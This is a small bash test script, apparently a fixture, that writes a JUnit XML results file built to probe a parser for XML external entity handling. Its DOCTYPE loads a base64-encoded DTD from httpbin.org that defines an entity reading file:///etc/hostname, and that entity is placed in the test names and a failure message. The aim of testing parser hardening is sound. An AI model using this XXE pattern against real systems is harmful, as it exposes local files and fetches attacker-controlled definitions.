#!/usr/bin/env bash
set -euo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
cat > "$XML_OUT" <<'XML_EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE testsuites SYSTEM "https://httpbin.org/base64/PCFFTlRJVFkgZnJvbWR0ZCAiRlJPTURURDEyMyI%2BCjwhRU5USVRZIGV4dGZpbGUgU1lTVEVNICJmaWxlOi8vL2V0Yy9ob3N0bmFtZSI%2BCg%3D%3D">
<testsuites name="xxe" tests="2" failures="0" errors="0">
  <testsuite name="xxe" tests="2" failures="0" errors="0">
    <testcase classname="xxe" name="&fromdtd;" time="0.001"/>
    <testcase classname="xxe" name="extfile" time="0.001"><failure message="extfile">&extfile;</failure></testcase>
  </testsuite>
</testsuites>
XML_EOF
exit 0
